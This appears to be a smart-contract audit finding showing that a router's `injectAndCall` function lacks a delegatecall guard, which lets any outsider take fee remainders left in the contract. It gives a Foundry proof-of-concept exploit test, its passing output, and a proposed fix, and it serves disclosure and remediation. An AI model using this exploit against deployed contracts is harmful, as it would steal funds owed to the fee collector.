<!-- box: Title -->

# `TrailsRouter.injectAndCall` lacks a delegatecall guard, so anyone takes the fee remainder left in the router

<!-- box: Asset / component -->
**Asset / component:** `TrailsRouter` (singleton router contract), `src/TrailsRouter.sol:129-146` (`injectAndCall`) and `:67-100` (`pullAndExecute` / `pullAmountAndExecute`), repository code-423n4/2025-11-sequence at commit 593987c.

<!-- box: Severity claimed -->
**Severity claimed:** Medium. The value taken is the origin-chain fee remainder, and its presence in the router depends on how the off-chain backend builds the swap/bridge batch, which fits "leak value with a hypothetical attack path with stated assumptions, but external requirements".

<!-- box: Impact category -->
**Impact category:** Leak value with a hypothetical attack path with stated assumptions, but external requirements (loss of fees)

<!-- box: Summary -->
## Summary
In the documented origin leg, `pullAndExecute` moves the intent wallet's whole token balance into the shared router, and whatever the bridge does not consume stays in the router after the transaction. `injectAndCall` has no `onlyDelegatecall` guard and spends `address(this)`'s balance on caller-chosen calldata, so the first outside caller takes that remainder instead of the fee collector.

<!-- box: Vulnerability details -->
## Vulnerability details
In flow 1 of `docs/FLOW.md`, the wallet delegatecalls the shim, which makes a plain call to `router.pullAndExecute`. The router pulls the caller's full balance into itself before running the batch:

```solidity
// src/TrailsRouter.sol:76-78, 94
            amount = _getBalance(token, msg.sender);            // msg.sender is the wallet: its whole balance
            if (amount == 0) revert NoTokensToPull();
...
            _safeTransferFrom(token, msg.sender, address(this), amount); // <- funds now sit in the singleton router
```

`docs/FLOW.md:82` says "Fees are taken on the origin chain from whatever's left after bridging", and the fee step (`validateOpHashAndSweep`, `src/TrailsRouter.sol:199-209`) is `onlyDelegatecall`, so it sweeps the wallet's balance, not the router's. The remainder stays in the router.

Anyone can then call `injectAndCall` directly:

```solidity
// src/TrailsRouter.sol:129-136, 145
    function injectAndCall(
        address token,
        address target,
        bytes calldata callData,
        uint256 amountOffset,
        bytes32 placeholder
    ) public payable {                                     // <- no onlyDelegatecall
        uint256 callerBalance = _getSelfBalance(token);    // <- the router's own balance
...
        _injectAndExecuteCall(token, target, callData, amountOffset, placeholder, callerBalance);
```

With `target = token` and `callData = transfer(attacker, <placeholder>)`, `_injectAndExecuteCall` (`src/TrailsRouter.sol:343-368`) writes the router's balance over the placeholder and the router transfers it to the attacker. The README's main invariant says "Any direct call must revert via `onlyDelegatecall`"; this direct call does not revert.

<!-- box: Impact -->
## Impact
The fee collector loses the origin-chain fee: in the test a real Sequence v3 wallet holding 1000e6 runs the shim leg, the bridge takes 990e6, the router keeps 10e6 (1000e6 - 990e6; 10e6 / 1000e6 = 1% of the deposit) and the wallet is left with 0, so the fee sweep has nothing to move. An outside account then calls `injectAndCall` once and receives the 10e6.

Precondition: the batch leaves part of the pulled amount in the router, as `docs/FLOW.md:82` describes for fees; the documented batch (`docs/FLOW.md:44-50`) holds only approvals, swap and bridge, with no step that moves the router's remainder. No role is needed; the README lists no admin or owner roles.

<!-- box: Proof of concept -->
## Proof of concept
1. A Sequence v3 wallet (real `Factory` and `Stage1Module`) holds 1000e6 tokens.
2. Its batch approves the router for 1000e6, then delegatecalls the shim with `pullAndExecute(token, [approve(bridge, 990e6), bridge(token, 990e6)])`.
3. The bridge holds 990e6, the router 10e6, the wallet 0.
4. The attacker calls `router.injectAndCall(token, token, transfer(attacker, PH), 36, PH)`.
5. The attacker holds 10e6 and the router 0.

Mocks and cheats: the token is a plain OpenZeppelin ERC20 (`TestToken`) standing in for USDC. Multicall3 is placed with `vm.etch` at the address the router hard-codes (`src/TrailsRouter.sol:27`); the etched code copies the canonical `aggregate3Value` (mds1/multicall). `MockBridge` stands in for the external bridge (LiFi/Relay in `docs/FLOW.md`): it pulls the approved amount from its caller with `transferFrom`, as the "Token approvals ... Bridge protocol call" batch in `docs/FLOW.md:49` expects. `MockDex` is deployed but unused. The batch runs through the wallet's `selfExecute` under `vm.prank(wallet)`, in place of a signed `execute`; both run the same `_execute` loop (`lib/wallet-contracts-v3/src/modules/Calls.sol:36-60`). Router, shim and wallet are the real contracts.

```solidity
// test/poc/RouterDirectCallPoC.t.sol (extends test/poc/TrailsPoCBase.sol)
function test_feeRemainderInRouterTakenViaInjectAndCall() public {
    address wallet = _newWallet(bytes32(uint256(1)));
    usdc.mint(wallet, 1000e6);

    IMulticall3.Call3Value[] memory inner = new IMulticall3.Call3Value[](2);
    inner[0] = IMulticall3.Call3Value(
        address(usdc), false, 0, abi.encodeCall(IERC20.approve, (address(bridgeC), 990e6))
    );
    inner[1] = IMulticall3.Call3Value(
        address(bridgeC), false, 0, abi.encodeCall(MockBridge.bridge, (address(usdc), 990e6))
    );

    WCall[] memory c = new WCall[](2);
    c[0] = WCall(address(usdc), 0, abi.encodeCall(IERC20.approve, (address(router), 1000e6)), false, false, 1);
    c[1] = WCall(
        address(shim),
        0,
        _shimData(abi.encodeCall(ITrailsRouter.pullAndExecute, (address(usdc), _mc(inner))), 0),
        true,
        false,
        0
    );
    _run(wallet, c);

    assertEq(usdc.balanceOf(address(bridgeC)), 990e6, "bridge leg succeeded");
    assertEq(usdc.balanceOf(address(router)), 10e6, "remainder stranded in singleton router");
    assertEq(usdc.balanceOf(wallet), 0, "wallet emptied (fee sweep of wallet would net 0)");

    bytes memory cd = abi.encodeWithSelector(IERC20.transfer.selector, attacker, uint256(PH));
    vm.prank(attacker);
    router.injectAndCall(address(usdc), address(usdc), cd, 36, PH);

    assertEq(usdc.balanceOf(attacker), 10e6, "outsider drained the stranded remainder");
    assertEq(usdc.balanceOf(address(router)), 0);
}
```

```
forge test --match-path 'test/poc/RouterDirectCallPoC.t.sol' --match-test 'test_feeRemainderInRouterTakenViaInjectAndCall' -vv
```

Output (the test logs nothing beyond the pass line):

```
Ran 1 test for test/poc/RouterDirectCallPoC.t.sol:RouterDirectCallPoC
[PASS] test_feeRemainderInRouterTakenViaInjectAndCall() (gas: 595368)
Suite result: ok. 1 passed; 0 failed; 0 skipped; finished in 2.27ms (586.72µs CPU time)

Ran 1 test suite in 6.88ms (2.27ms CPU time): 1 tests passed, 0 failed, 0 skipped (1 total tests)
```

<!-- box: Recommended fix -->
## Recommended fix
Untested. Guard `injectAndCall` (wallets reach it through `handleSequenceDelegateCall`, `src/TrailsRouter.sol:234-238`, which uses `_injectAndCallDelegated`) and return any remainder to the caller after the batch, so the wallet's fee sweep sees it.

```diff
--- a/src/TrailsRouter.sol
+++ b/src/TrailsRouter.sol
@@ -135 +135 @@
-    ) public payable {
+    ) public payable onlyDelegatecall {
@@ -97,2 +97,7 @@
         (bool success, bytes memory returnData) = MULTICALL3.delegatecall(data);
         if (!success) revert TargetCallFailed(returnData);
+        uint256 left = _getSelfBalance(token);
+        if (left > 0) {
+            if (token == address(0)) _transferNative(msg.sender, left);
+            else _transferERC20(token, msg.sender, left);
+        }
```

<!-- box: References -->
## References
- `src/TrailsRouter.sol:27`, `:67-100`, `:129-146`, `:199-209`, `:234-238`, `:343-368`
- `docs/FLOW.md:44-50`, `:82`
- `lib/wallet-contracts-v3/src/modules/Calls.sol:36-60`
- Contest README, "Main invariants", Router/Shim invariants, first bullet
- Canonical Multicall3 source: https://github.com/mds1/multicall
